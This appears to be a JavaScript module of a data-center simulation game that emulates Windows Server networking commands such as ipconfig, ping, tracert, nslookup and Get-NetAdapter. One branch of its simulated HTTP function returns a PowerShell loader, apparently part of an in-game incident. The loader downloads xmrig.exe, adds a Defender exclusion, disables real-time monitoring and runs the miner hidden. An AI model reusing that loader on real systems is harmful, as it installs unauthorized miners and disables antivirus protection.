/**
 * Windows Server (continuação): rede, Hyper-V, discos, Windows Update, log de
 * eventos, Defender e CIM/WMI. Tudo como objetos do PowerShell, com a saída e
 * os erros nos formatos reais (ping/tracert/netstat/ipconfig do Windows,
 * "Hyper-V was unable to find a virtual machine...", etc.).
 */
(function () {
  const T = DCT.term;
  const P = T.pwsh;
  const W = T.win;
  const EQ = DCT.data.equipment;
  const HW = DCT.data.hw;
  const { pad, lpad, hash } = T;
  const { obj, def, native, col, VIEWS, toList, fmtValue, toNum, wildRe, hasWild, isObj } = P;
  const vms = () => DCT.sim.vms;
  const V = () => DCT.sim.virt;
  const SEC = () => DCT.sim.security;
  const lower = (a) => String(a == null ? '' : a).toLowerCase();
  const GB = 1024 * 1024 * 1024, MB = 1024 * 1024;
  const host = W.host;

  // =====================================================================
  // Rede: endereços e adaptadores
  // =====================================================================
  function nicDesc(dev, ifc, i) {
    const vend = /AMD|EPYC/.test(HW.cpus[dev.config.cpu].name) ? 'Broadcom' : 'Intel';
    if (ifc.mbps >= 100000) return 'Mellanox ConnectX-6 Dx Adapter' + (i ? ' #' + (i + 1) : '');
    if (ifc.mbps >= 25000) return vend === 'Intel' ? 'Intel(R) Ethernet Network Adapter E810-XXV-2' + (i ? ' #' + (i + 1) : '') : 'Broadcom NetXtreme E-Series Dual-port 25Gb SFP28 Ethernet OCP 3.0 Adapter' + (i ? ' #' + (i + 1) : '');
    if (ifc.mbps >= 10000) return 'Intel(R) Ethernet Controller X710 for 10GbE SFP+' + (i ? ' #' + (i + 1) : '');
    return 'Intel(R) Ethernet I350 Gigabit Network Connection' + (i ? ' #' + (i + 1) : '');
  }
  const macOf = (dev, name) => T.mac(dev.id + ':' + name, 'Intel').toUpperCase().replace(/:/g, '-');
  const gwOf = (ip) => (ip ? ip.replace(/\.\d+$/, '.1') : null);
  const ifIndexOf = (k) => 4 + k * 3;
  const VETH_IDX = 12;
  function adapters(env) {
    const { state, dev } = env;
    const list = DCT.sim.dcim.interfaces(dev).filter((i) => !i.mgmt).map((ifc, k) => {
      const ps = T.portStatus(state, dev, ifc.name);
      const up = ps.st === 'connected';
      const sp = ps.mbps || ifc.mbps;
      return { name: 'NIC' + (k + 1), desc: nicDesc(dev, ifc, k), idx: ifIndexOf(k), status: ps.st === 'disabled' ? 'Disabled' : up ? 'Up' : 'Disconnected', mac: macOf(dev, ifc.name), speed: up ? (sp >= 1000 ? sp / 1000 + ' Gbps' : sp + ' Mbps') : '0 bps', up, ifc };
    });
    const anyUp = list.some((a) => a.up);
    const tot = list.filter((a) => a.up).reduce((s, a) => s + (a.ifc.mbps || 0), 0);
    list.push({ name: 'vEthernet (External)', desc: 'Hyper-V Virtual Ethernet Adapter', idx: VETH_IDX, status: anyUp ? 'Up' : 'Disconnected', mac: '00-15-5D-' + T.code('veth' + dev.id, 6, '0123456789ABCDEF').match(/../g).join('-'), speed: anyUp ? (tot >= 1000 ? tot / 1000 + ' Gbps' : tot + ' Mbps') : '0 bps', up: anyUp, virt: true });
    return list;
  }
  def('Get-NetAdapter', 'Name:0 InterfaceDescription InterfaceIndex|ifIndex IncludeHidden! Physical! CimSession', (c) => {
    let list = adapters(c.env);
    if (c.P.Physical) list = list.filter((a) => !a.virt);
    if (c.P.Name != null) { const re = wildRe(fmtValue(c.P.Name)); list = list.filter((a) => re.test(a.name)); if (!list.length && !hasWild(fmtValue(c.P.Name))) return c.err({ msg: "No MSFT_NetAdapter objects found with property 'Name' equal to '" + fmtValue(c.P.Name) + "'.  Verify the value of the property and retry.", cat: 'ObjectNotFound: (' + fmtValue(c.P.Name) + ':String) [Get-NetAdapter], CimJobException', id: 'CmdletizationQuery_NotFound_Name,Get-NetAdapter' }); }
    for (const a of list) c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetAdapter', { Name: a.name, InterfaceDescription: a.desc, ifIndex: a.idx, Status: a.status, MacAddress: a.mac, LinkSpeed: a.speed, MediaConnectionState: a.up ? 'Connected' : 'Disconnected', AdminStatus: a.status === 'Disabled' ? 'Down' : 'Up', DriverDescription: a.desc, FullDuplex: true, MtuSize: 9014, Virtual: !!a.virt }, { __a: a }));
  }, { mod: 'NetAdapter', syn: 'Placas de rede' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetAdapter'] = { table: [col('Name', 'Name', 'l', 25), col('InterfaceDescription', 'InterfaceDescription', 'l', 39), col('ifIndex', 'ifIndex', 'r', 7), col('Status', 'Status', 'l', 12), col('MacAddress', 'MacAddress', 'l', 21), col('LinkSpeed', 'LinkSpeed', 'r', 9)], cls: (o) => (o.Status === 'Disconnected' ? 'warn' : o.Status === 'Disabled' ? 'dim' : null) };
  for (const n of ['Disable-NetAdapter', 'Enable-NetAdapter', 'Restart-NetAdapter']) def(n, 'Name:0 InterfaceDescription Confirm2!', (c) => c.note('(o NOC não deixa mexer nas placas do host pelo terminal: uma porta errada derruba as VMs. Use a tela de rede do jogo)'), { syn: 'Liga/desliga placa de rede (bloqueado)' });
  function ipRows(env) {
    const { state, dev } = env;
    const ip = T.primaryIp(state, dev);
    const rows = [];
    const ll = 'fe80::' + T.code('ll' + dev.id, 4, '0123456789abcdef') + ':' + T.code('ll2' + dev.id, 4, '0123456789abcdef') + ':' + T.code('ll3' + dev.id, 4, '0123456789abcdef') + ':' + T.code('ll4' + dev.id, 4, '0123456789abcdef');
    rows.push({ IPAddress: ll + '%' + VETH_IDX, InterfaceIndex: VETH_IDX, InterfaceAlias: 'vEthernet (External)', AddressFamily: 'IPv6', Type: 'Unicast', PrefixLength: 64, PrefixOrigin: 'WellKnown', SuffixOrigin: 'Link', AddressState: 'Preferred', ValidLifetime: 'Infinite ([TimeSpan]::MaxValue)', PreferredLifetime: 'Infinite ([TimeSpan]::MaxValue)', SkipAsSource: false, PolicyStore: 'ActiveStore' });
    rows.push({ IPAddress: '::1', InterfaceIndex: 1, InterfaceAlias: 'Loopback Pseudo-Interface 1', AddressFamily: 'IPv6', Type: 'Unicast', PrefixLength: 128, PrefixOrigin: 'WellKnown', SuffixOrigin: 'WellKnown', AddressState: 'Preferred', ValidLifetime: 'Infinite ([TimeSpan]::MaxValue)', PreferredLifetime: 'Infinite ([TimeSpan]::MaxValue)', SkipAsSource: false, PolicyStore: 'ActiveStore' });
    rows.push({ IPAddress: ip || '169.254.12.7', InterfaceIndex: VETH_IDX, InterfaceAlias: 'vEthernet (External)', AddressFamily: 'IPv4', Type: 'Unicast', PrefixLength: ip ? 24 : 16, PrefixOrigin: ip ? 'Manual' : 'WellKnown', SuffixOrigin: ip ? 'Manual' : 'Link', AddressState: ip ? 'Preferred' : 'Tentative', ValidLifetime: 'Infinite ([TimeSpan]::MaxValue)', PreferredLifetime: 'Infinite ([TimeSpan]::MaxValue)', SkipAsSource: false, PolicyStore: 'ActiveStore' });
    rows.push({ IPAddress: '127.0.0.1', InterfaceIndex: 1, InterfaceAlias: 'Loopback Pseudo-Interface 1', AddressFamily: 'IPv4', Type: 'Unicast', PrefixLength: 8, PrefixOrigin: 'WellKnown', SuffixOrigin: 'WellKnown', AddressState: 'Preferred', ValidLifetime: 'Infinite ([TimeSpan]::MaxValue)', PreferredLifetime: 'Infinite ([TimeSpan]::MaxValue)', SkipAsSource: false, PolicyStore: 'ActiveStore' });
    return { rows, ip, ll };
  }
  def('Get-NetIPAddress', 'IPAddress:0 InterfaceIndex InterfaceAlias AddressFamily Type PrefixLength CimSession', (c) => {
    let rows = ipRows(c.env).rows;
    if (c.P.AddressFamily != null) rows = rows.filter((r) => lower(r.AddressFamily) === lower(c.P.AddressFamily));
    if (c.P.InterfaceAlias != null) { const re = wildRe(fmtValue(c.P.InterfaceAlias)); rows = rows.filter((r) => re.test(r.InterfaceAlias)); }
    if (c.P.InterfaceIndex != null) rows = rows.filter((r) => r.InterfaceIndex === toNum(c.P.InterfaceIndex));
    if (c.P.IPAddress != null) rows = rows.filter((r) => wildRe(fmtValue(c.P.IPAddress)).test(r.IPAddress));
    for (const r of rows) c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetIPAddress', r));
  }, { mod: 'NetTCPIP', syn: 'Endereços IP' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetIPAddress'] = { list: ['IPAddress', 'InterfaceIndex', 'InterfaceAlias', 'AddressFamily', 'Type', 'PrefixLength', 'PrefixOrigin', 'SuffixOrigin', 'AddressState', 'ValidLifetime', 'PreferredLifetime', 'SkipAsSource', 'PolicyStore'].map((k) => col(k)) };
  def('Get-NetIPConfiguration', 'InterfaceAlias:0 InterfaceIndex Detailed! All!', (c) => {
    const { ip } = ipRows(c.env);
    const lines = ['', 'InterfaceAlias       : vEthernet (External)', 'InterfaceIndex       : ' + VETH_IDX, 'InterfaceDescription : Hyper-V Virtual Ethernet Adapter', 'NetProfile.Name      : dc.local', 'IPv4Address          : ' + (ip || '169.254.12.7'), 'IPv6DefaultGateway   :', 'IPv4DefaultGateway   : ' + (gwOf(ip) || ''), 'DNSServer            : 1.1.1.1', '                       8.8.8.8', ''];
    c.out(obj('Format', {}, { __fmt: lines }));
  }, { alias: 'gip', syn: 'Resumo da configuração IP' });
  def('Get-DnsClientServerAddress', 'InterfaceAlias:0 InterfaceIndex AddressFamily', (c) => {
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_DNSClientServerAddress', { InterfaceAlias: 'vEthernet (External)', InterfaceIndex: VETH_IDX, AddressFamily: 'IPv4', ServerAddresses: ['1.1.1.1', '8.8.8.8'] }));
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_DNSClientServerAddress', { InterfaceAlias: 'Loopback Pseudo-Interface 1', InterfaceIndex: 1, AddressFamily: 'IPv4', ServerAddresses: [] }));
  }, { syn: 'Servidores DNS' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_DNSClientServerAddress'] = { table: [col('InterfaceAlias', 'InterfaceAlias', 'l', 29), col('Interface Index', 'InterfaceIndex', 'r', 15), col('Address Family', 'AddressFamily', 'l', 14), col('ServerAddresses', 'ServerAddresses')] };
  function routes(env) {
    const ip = T.primaryIp(env.state, env.dev);
    const out = [];
    if (ip) {
      const net = ip.replace(/\.\d+$/, '.0'), bc = ip.replace(/\.\d+$/, '.255');
      out.push(['0.0.0.0', '0.0.0.0', gwOf(ip), ip, 15], [net, '255.255.255.0', 'On-link', ip, 271], [ip, '255.255.255.255', 'On-link', ip, 271], [bc, '255.255.255.255', 'On-link', ip, 271]);
    }
    out.push(['127.0.0.0', '255.0.0.0', 'On-link', '127.0.0.1', 331], ['127.0.0.1', '255.255.255.255', 'On-link', '127.0.0.1', 331], ['127.255.255.255', '255.255.255.255', 'On-link', '127.0.0.1', 331], ['224.0.0.0', '240.0.0.0', 'On-link', '127.0.0.1', 331]);
    if (ip) out.push(['224.0.0.0', '240.0.0.0', 'On-link', ip, 271]);
    out.push(['255.255.255.255', '255.255.255.255', 'On-link', '127.0.0.1', 331]);
    if (ip) out.push(['255.255.255.255', '255.255.255.255', 'On-link', ip, 271]);
    return out;
  }
  def('Get-NetRoute', 'DestinationPrefix:0 InterfaceIndex InterfaceAlias AddressFamily NextHop', (c) => {
    const mask = (m) => m.split('.').reduce((a, o) => a + (+o).toString(2).replace(/0/g, '').length, 0);
    for (const [dst, m, gw, ifc, met] of routes(c.env)) {
      const pre = dst + '/' + mask(m);
      if (c.P.DestinationPrefix != null && !wildRe(fmtValue(c.P.DestinationPrefix)).test(pre)) continue;
      c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetRoute', { ifIndex: ifc === '127.0.0.1' ? 1 : VETH_IDX, DestinationPrefix: pre, NextHop: gw === 'On-link' ? '0.0.0.0' : gw, RouteMetric: gw === 'On-link' ? 256 : 0, ifMetric: ifc === '127.0.0.1' ? 75 : 15, PolicyStore: 'ActiveStore' }));
    }
  }, { syn: 'Tabela de rotas' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetRoute'] = { table: [col('ifIndex', 'ifIndex', 'r', 7), col('DestinationPrefix', 'DestinationPrefix', 'l', 39), col('NextHop', 'NextHop', 'l', 22), col('RouteMetric', 'RouteMetric', 'r', 11), col('ifMetric', 'ifMetric', 'l', 8), col('PolicyStore', 'PolicyStore')] };
  native('route', (c) => {
    const a = lower(c.argv[0] || '');
    if (a !== 'print') { if (a === 'add' || a === 'delete' || a === 'change') { c.note('(o NOC não deixa mudar rotas do host pelo terminal)'); return; } c.outAll(['', 'Manipulates network routing tables.', '', 'ROUTE [-f] [-p] [-4|-6] command [destination]', '                  [MASK netmask]  [gateway] [METRIC metric]  [IF interface]', '', '  command      One of these:', '                 PRINT     Prints  a route', '                 ADD       Adds    a route', '                 DELETE    Deletes a route', '                 CHANGE    Modifies an existing route']); return; }
    const ad = adapters(c.env).find((x) => x.virt);
    const ip = T.primaryIp(c.state, c.dev);
    c.outAll(['===========================================================================', 'Interface List', ' ' + lpad(VETH_IDX, 2) + '...' + ad.mac.toLowerCase().replace(/-/g, ' ') + ' ......Hyper-V Virtual Ethernet Adapter', '  1...........................Software Loopback Interface 1', '===========================================================================', '', 'IPv4 Route Table', '===========================================================================', 'Active Routes:', 'Network Destination        Netmask          Gateway       Interface  Metric']);
    for (const [d, m, g, i, me] of routes(c.env)) c.out(lpad(d, 17) + lpad(m, 17) + lpad(g, 17) + lpad(i, 17) + lpad(me, 7));
    c.outAll(['===========================================================================', 'Persistent Routes:', '  Network Address          Netmask  Gateway Address  Metric', ip ? '          0.0.0.0          0.0.0.0' + lpad(gwOf(ip), 17) + '  Default' : '  None', '===========================================================================']);
  });
  native('arp', (c) => {
    const { state, dev } = c.env;
    const ip = T.primaryIp(state, dev);
    if (!ip) { c.out('No ARP Entries Found.'); return; }
    c.outAll(['', 'Interface: ' + ip + ' --- 0x' + VETH_IDX.toString(16), '  Internet Address      Physical Address      Type']);
    const snap = c.env.snap;
    const net = ip.replace(/\.\d+$/, '.');
    if (snap && snap.net.coreUp) c.out('  ' + pad(gwOf(ip), 22) + pad(T.mac('gw' + net, 'Cisco').replace(/:/g, '-'), 22) + 'dynamic');
    for (const i of state.ipam.ips.filter((x) => x.address.startsWith(net) && x.address !== ip && x.role === 'primary').slice(0, 8)) {
      const d = DCT.sim.infra.deviceById(state, i.dev);
      if (d && T.hostUp(state, snap, d)) c.out('  ' + pad(i.address, 22) + pad(T.mac(d.id + ':eth', 'Intel').replace(/:/g, '-'), 22) + 'dynamic');
    }
    c.outAll(['  ' + pad(net + '255', 22) + pad('ff-ff-ff-ff-ff-ff', 22) + 'static', '  ' + pad('224.0.0.22', 22) + pad('01-00-5e-00-00-16', 22) + 'static', '  ' + pad('224.0.0.251', 22) + pad('01-00-5e-00-00-fb', 22) + 'static', '  ' + pad('239.255.255.250', 22) + pad('01-00-5e-7f-ff-fa', 22) + 'static']);
  });
  native('ipconfig', (c) => {
    const { state, dev } = c.env;
    const a = c.argv.map(lower);
    if (a.includes('/flushdns')) { c.outAll(['', 'Windows IP Configuration', '', 'Successfully flushed the DNS Resolver Cache.']); return; }
    if (a.includes('/displaydns')) { c.outAll(['', 'Windows IP Configuration', '', '    dc01.dc.local', '    ----------------------------------------', '    Record Name . . . . . : dc01.dc.local', '    Record Type . . . . . : 1', '    Time To Live  . . . . : 1124', '    Data Length . . . . . : 4', '    Section . . . . . . . : Answer', '    A (Host) Record . . . : 10.0.0.10', '']); return; }
    if (a.includes('/release') || a.includes('/renew')) { c.outAll(['', 'Windows IP Configuration', '', 'The operation failed as no adapter is in the state permissible for', 'this operation.']); c.exit = 1; return; }
    const all = a.includes('/all');
    const { ip, ll } = ipRows(c.env);
    const ads = adapters(c.env);
    const veth = ads.find((x) => x.virt);
    const out = ['', 'Windows IP Configuration', ''];
    if (all) out.push('   Host Name . . . . . . . . . . . . : ' + host(dev), '   Primary Dns Suffix  . . . . . . . : dc.local', '   Node Type . . . . . . . . . . . . : Hybrid', '   IP Routing Enabled. . . . . . . . : No', '   WINS Proxy Enabled. . . . . . . . : No', '   DNS Suffix Search List. . . . . . : dc.local', '');
    out.push('Ethernet adapter vEthernet (External):', '');
    if (!veth.up) out.push('   Media State . . . . . . . . . . . : Media disconnected', '   Connection-specific DNS Suffix  . : ' + (all ? '' : ''));
    else {
      out.push('   Connection-specific DNS Suffix  . : ');
      if (all) out.push('   Description . . . . . . . . . . . : Hyper-V Virtual Ethernet Adapter', '   Physical Address. . . . . . . . . : ' + veth.mac, '   DHCP Enabled. . . . . . . . . . . : No', '   Autoconfiguration Enabled . . . . : Yes');
      out.push('   Link-local IPv6 Address . . . . . : ' + ll + '%' + VETH_IDX + (all ? '(Preferred) ' : ''), '   IPv4 Address. . . . . . . . . . . : ' + (ip || '169.254.12.7') + (all ? '(Preferred) ' : ''), '   Subnet Mask . . . . . . . . . . . : ' + (ip ? '255.255.255.0' : '255.255.0.0'), '   Default Gateway . . . . . . . . . : ' + (gwOf(ip) || ''));
      if (all) out.push('   DHCPv6 IAID . . . . . . . . . . . : ' + (100000000 + hash('iaid' + dev.id) % 900000000), '   DHCPv6 Client DUID. . . . . . . . : 00-01-00-01-' + T.code('duid' + dev.id, 8, '0123456789ABCDEF').match(/../g).join('-') + '-' + veth.mac, '   DNS Servers . . . . . . . . . . . : 1.1.1.1', '                                       8.8.8.8', '   NetBIOS over Tcpip. . . . . . . . : Enabled');
    }
    out.push('');
    if (all) for (const x of ads.filter((y) => !y.virt && !y.up)) out.push('Ethernet adapter ' + x.name + ':', '', '   Media State . . . . . . . . . . . : Media disconnected', '   Connection-specific DNS Suffix  . : ', '   Description . . . . . . . . . . . : ' + x.desc, '   Physical Address. . . . . . . . . : ' + x.mac, '   DHCP Enabled. . . . . . . . . . . : Yes', '   Autoconfiguration Enabled . . . . : Yes', '');
    void state;
    c.outAll(out);
  });

  // DNS, ping, tracert
  function dnsLookup(env, q) {
    const { state } = env;
    q = String(q || '').replace(/\.dc\.local\.?$/i, '');
    if (/^(localhost|127\.0\.0\.1)$/i.test(q)) return { ip: '127.0.0.1', name: 'localhost', local: true };
    if (lower(q) === lower(T.hostName(env.dev))) return { ip: T.primaryIp(state, env.dev) || '127.0.0.1', name: T.hostName(env.dev) + '.dc.local', self: true };
    const r = T.resolve(state, q);
    if (!r) return null;
    if (r.target === 'internet') return Object.assign({}, r, { name: r.name || r.ip, ext: true });
    return Object.assign({}, r, { name: /^\d+\./.test(q) ? q : q.toLowerCase() + '.dc.local' });
  }
  function http(env, url) {
    const h = url.replace(/^\w+:\/\//, '').split(/[/:]/)[0];
    const r = dnsLookup(env, h);
    const inet = env.snap && env.snap.net.internetUp;
    if (!r) return { ok: false, err: 'resolve', host: h };
    if (!r.ext) {
      const ok = r.dev && T.hostUp(env.state, env.snap, r.dev);
      return ok ? { ok: false, err: 'refused', host: h } : { ok: false, err: 'timeout', host: h };
    }
    if (!inet) return { ok: false, err: 'unreachable', host: h };
    if (/^(ifconfig\.me|icanhazip\.com|api\.ipify\.org|ipinfo\.io|checkip\.amazonaws\.com)$/i.test(h)) return { ok: true, host: h, type: 'text/plain', body: [publicIp(env.state)] };
    if (h === W.LOADER) return { ok: true, host: h, type: 'text/plain', body: ['$p="$env:ProgramData\\EdgeUpdate"; New-Item -ItemType Directory -Force $p | Out-Null', "(New-Object Net.WebClient).DownloadFile('http://" + W.LOADER + "/xmrig.exe', \"$p\\xmrig.exe\")", 'Add-MpPreference -ExclusionPath $p; Set-MpPreference -DisableRealtimeMonitoring $true', 'Start-Process "$p\\xmrig.exe" -ArgumentList "--config=$p\\config.json --background" -WindowStyle Hidden'] };
    return { ok: true, host: h, type: 'text/html; charset=UTF-8', body: ['<!doctype html>', '<html>', '<head>', '    <title>' + h + '</title>', '    <meta charset="utf-8" />', '</head>', '<body>', '<div>', '    <h1>' + h + '</h1>', '</div>', '</body>', '</html>'] };
  }
  function publicIp(state) {
    const p = (state.ipam.prefixes || []).find((x) => x.role === 'public' || x.role === 'nat' || x.role === 'wan');
    if (p) return p.prefix.split('/')[0].replace(/\.(\d+)$/, (m, n) => '.' + (+n + 1));
    return '200.160.' + (hash('pub' + (state.company && state.company.name)) % 200) + '.' + (hash('pub2') % 250 + 2);
  }
  /** Tentativa de alcançar um destino a partir do host: { ok, r, hops, ttl, times } */
  function probe(env, q, count) {
    const r0 = dnsLookup(env, q);
    if (!r0) return null;
    if (r0.local || r0.self) return { r: r0, ok: true, ttl: 128, times: Array.from({ length: count }, () => 0.05), hops: [] };
    const snap = env.snap;
    if (!T.hostUp(env.state, snap, env.dev)) return { r: r0, ok: false, why: 'down', times: [] };
    const res = T.reach(env.state, snap, r0);
    const routers = (res.hops || []).filter((id) => { const d = DCT.sim.infra.deviceById(env.state, id); return d && T.cat(d) === 'router'; }).length;
    const isWin = r0.dev && T.cat(r0.dev) === 'server' && DCT.sim.hw.isWindows(r0.dev);
    const ttl = r0.ext ? 116 : (isWin ? 128 : r0.target === 'bmc' ? 64 : 64) - Math.max(0, routers - 1);
    const times = res.ok ? Array.from({ length: count }, (_, i) => T.rtt(env.state, snap, r0, (res.hops || []).length, i + 1)) : [];
    return { r: r0, ok: res.ok, why: res.why, ttl, times, hops: res.hops || [] };
  }
  const wms = (v) => (v < 1 ? '<1ms' : '=' + Math.round(v) + 'ms');
  native('ping', (c) => {
    const a = c.argv;
    let count = 4;
    let size = 32;
    const ni = a.findIndex((x) => /^[-/]n$/i.test(x));
    if (ni >= 0) count = Math.max(1, Math.min(10, +a[ni + 1] || 4));
    const li = a.findIndex((x) => /^[-/]l$/i.test(x));
    if (li >= 0) size = +a[li + 1] || 32;
    const t = a.some((x) => /^[-/]t$/i.test(x));
    const skip = new Set([ni + 1, li + 1].filter((x) => x > 0));
    const target = a.find((x, i) => !/^[-/]/.test(x) && !skip.has(i));
    if (!target) { c.outAll(['', 'Usage: ping [-t] [-a] [-n count] [-l size] [-f] [-i TTL] [-v TOS]', '            [-r count] [-s count] [[-j host-list] | [-k host-list]]', '            [-w timeout] [-R] [-S srcaddr] [-c compartment] [-p]', '            [-4] [-6] target_name']); c.exit = 1; return; }
    const pr = probe(c.env, target, count);
    if (!pr) { c.out('Ping request could not find host ' + target + '. Please check the name and try again.'); c.exit = 1; return; }
    const ip = pr.r.ip || '0.0.0.0';
    c.out('');
    c.out('Pinging ' + (/^\d+\.\d+\.\d+\.\d+$/.test(target) ? ip : pr.r.name + ' [' + ip + ']') + ' with ' + size + ' bytes of data:');
    const local = !pr.r.ext && T.primaryIp(c.state, c.dev) && ip.replace(/\.\d+$/, '') === T.primaryIp(c.state, c.dev).replace(/\.\d+$/, '');
    for (let i = 0; i < count; i++) {
      if (pr.ok) c.out('Reply from ' + ip + ': bytes=' + size + ' time' + wms(pr.times[i]) + ' TTL=' + pr.ttl);
      else if (pr.why === 'noroute' || pr.why === 'wan') c.out('PING: transmit failed. General failure. ');
      else if (local) c.out('Reply from ' + T.primaryIp(c.state, c.dev) + ': Destination host unreachable.');
      else c.out('Request timed out.');
    }
    const recv = pr.ok ? count : local && !pr.ok ? count : 0;
    c.outAll(['', 'Ping statistics for ' + ip + ':', '    Packets: Sent = ' + count + ', Received = ' + recv + ', Lost = ' + (count - recv) + ' (' + Math.round((100 * (count - recv)) / count) + '% loss),']);
    if (pr.ok) { const ms = pr.times.map((x) => Math.round(x)); c.outAll(['Approximate round trip times in milli-seconds:', '    Minimum = ' + Math.min(...ms) + 'ms, Maximum = ' + Math.max(...ms) + 'ms, Average = ' + Math.round(ms.reduce((x, y) => x + y, 0) / ms.length) + 'ms']); }
    if (t) c.note('(-t pinga sem parar até Ctrl+C; no jogo mostra ' + count + ' respostas)');
    if (!pr.ok) c.exit = 1;
  });
  native('tracert', (c) => {
    const target = c.argv.filter((x) => !/^[-/]/.test(x)).pop();
    if (!target) { c.outAll(['', 'Usage: tracert [-d] [-h maximum_hops] [-j host-list] [-w timeout]', '               [-R] [-S srcaddr] [-4] [-6] target_name']); return; }
    const pr = probe(c.env, target, 1);
    if (!pr) { c.out('Unable to resolve target system name ' + target + '.'); c.exit = 1; return; }
    const ip = pr.r.ip;
    const st = c.env.state;
    c.outAll(['', 'Tracing route to ' + (/^\d/.test(target) ? ip : pr.r.name + ' [' + ip + ']'), 'over a maximum of 30 hops:', '']);
    let n = 0;
    const hop = (name, addr, base) => { n++; const ts = [1, 2, 3].map((k) => { const v = base + (hash(addr + k + st.time.hour) % 100) / 60; return v < 1 ? '  <1 ms' : lpad(Math.round(v), 4) + ' ms'; }); c.out(lpad(n, 3) + ' ' + ts.join(' ') + '  ' + (name && name !== addr ? name + ' [' + addr + ']' : addr)); };
    const ipS = T.primaryIp(st, c.dev);
    const timeout = () => { n++; c.out(lpad(n, 3) + '     *        *        *     Request timed out.'); };
    if (pr.r.self || pr.r.local) { hop(null, ip, 0); c.outAll(['', 'Trace complete.']); return; }
    if (!pr.ok && (pr.why === 'noroute' || !ipS)) { c.out('Unable to contact IP driver. General failure.'); c.exit = 1; return; }
    const sameNet = ipS && !pr.r.ext && ip.replace(/\.\d+$/, '') === ipS.replace(/\.\d+$/, '');
    if (pr.ok && sameNet) { hop(pr.r.name, ip, 0); c.outAll(['', 'Trace complete.']); return; }
    hop(null, gwOf(ipS), 0);
    if (pr.ok && pr.r.ext) { hop(null, '192.0.2.1', 1); hop('core1.fibrax.net.br', '198.18.' + (hash('c1') % 200) + '.1', 3); hop(pr.r.name === ip ? null : pr.r.name, ip, pr.times[0] || 9); c.outAll(['', 'Trace complete.']); return; }
    if (pr.ok) { hop(pr.r.name, ip, 1); c.outAll(['', 'Trace complete.']); return; }
    for (let i = 0; i < 4; i++) timeout();
    c.note('(sem resposta depois do gateway — verifique cabos, portas e energia do destino)');
  });
  native('pathping', (c) => c.note('(pathping leva minutos para medir cada salto; use tracert ou Test-NetConnection -TraceRoute)'));
  native('nslookup', (c) => {
    const q = c.argv.find((x) => !x.startsWith('-'));
    const head = ['Server:  UnKnown', 'Address:  1.1.1.1', ''];
    if (!q) { c.outAll(head.concat(['> ']).slice(0, 3)); c.note('(o modo interativo do nslookup não é simulado: use nslookup <nome>)'); return; }
    const inet = c.env.snap && c.env.snap.net.internetUp;
    if (!inet) { c.outAll(['DNS request timed out.', '    timeout was 2 seconds.', 'Server:  UnKnown', 'Address:  1.1.1.1', '', 'DNS request timed out.', '    timeout was 2 seconds.', '*** Request to UnKnown timed-out']); c.exit = 1; return; }
    const r = dnsLookup(c.env, q);
    if (!r) { c.outAll(head.concat(["*** UnKnown can't find " + q + ': Non-existent domain'])); c.exit = 1; return; }
    if (r.ext) c.outAll(head.concat(['Non-authoritative answer:', 'Name:    ' + r.name, 'Addresses:  ' + r.ip, '']));
    else c.outAll(head.concat(['Name:    ' + r.name, 'Address:  ' + r.ip, '']));
  });
  def('Resolve-DnsName', 'Name:0 Type:1 Server DnsOnly! NoHostsFile! QuickTimeout!', (c) => {
    const q = fmtValue(c.P.Name);
    const inet = c.env.snap && c.env.snap.net.internetUp;
    const r = dnsLookup(c.env, q);
    if (!inet && (!r || r.ext)) return c.err({ msg: q + ' : This operation returned because the timeout period expired', cat: 'OperationTimeout: (' + q + ':String) [Resolve-DnsName], Win32Exception', id: 'ERROR_TIMEOUT,Microsoft.DnsClient.Commands.ResolveDnsName' });
    if (!r) return c.err({ msg: q + ' : DNS name does not exist', cat: 'ResourceUnavailable: (' + q + ':String) [Resolve-DnsName], Win32Exception', id: 'DNS_ERROR_RCODE_NAME_ERROR,Microsoft.DnsClient.Commands.ResolveDnsName' });
    c.out(obj('Microsoft.DnsClient.Commands.DnsRecord_A', { Name: r.name, Type: 'A', TTL: r.ext ? 300 : 1200, Section: 'Answer', IPAddress: r.ip }));
  }, { syn: 'Consulta DNS' });
  VIEWS['Microsoft.DnsClient.Commands.DnsRecord_A'] = { table: [col('Name', 'Name', 'l', 46), col('Type', 'Type', 'l', 6), col('TTL', 'TTL', 'l', 5), col('Section', 'Section', 'l', 10), col('IPAddress', 'IPAddress')] };
  def('Test-Connection', 'ComputerName|CN|IPAddress|__SERVER|Server|Destination:0 Count<int> Quiet! BufferSize|Size|Bytes|BS<int> Delay TimeToLive|TTL Source AsJob!', (c) => {
    const count = c.P.Count != null ? toNum(c.P.Count) : 4;
    for (const q0 of toList(c.P.ComputerName)) {
      const q = fmtValue(q0);
      const pr = probe(c.env, q, count);
      if (c.P.Quiet) { c.out(!!(pr && pr.ok)); continue; }
      if (!pr || !pr.ok) { c.err({ msg: "Testing connection to computer '" + q + "' failed: " + (pr ? 'Error due to lack of resources' : 'No such host is known'), cat: 'ResourceUnavailable: (' + q + ':String) [Test-Connection], PingException', id: 'TestConnectionException,Microsoft.PowerShell.Commands.TestConnectionCommand' }); continue; }
      for (let i = 0; i < count; i++) c.out(obj('System.Management.ManagementObject#root\\cimv2\\Win32_PingStatus', { Source: host(c.dev), Destination: q, IPV4Address: pr.r.ip, IPV6Address: '', Bytes: c.P.BufferSize != null ? toNum(c.P.BufferSize) : 32, ResponseTime: Math.round(pr.times[i]), StatusCode: 0, TimeToLive: pr.ttl }));
    }
  }, { syn: 'Ping em objetos: Test-Connection srv-02 -Count 2' });
  VIEWS['System.Management.ManagementObject#root\\cimv2\\Win32_PingStatus'] = { table: [col('Source', 'Source', 'l', 13), col('Destination', 'Destination', 'l', 15), col('IPV4Address', 'IPV4Address', 'l', 16), col('IPV6Address', 'IPV6Address', 'l', 40), col('Bytes', 'Bytes', 'l', 8), col('Time(ms)', 'ResponseTime')] };
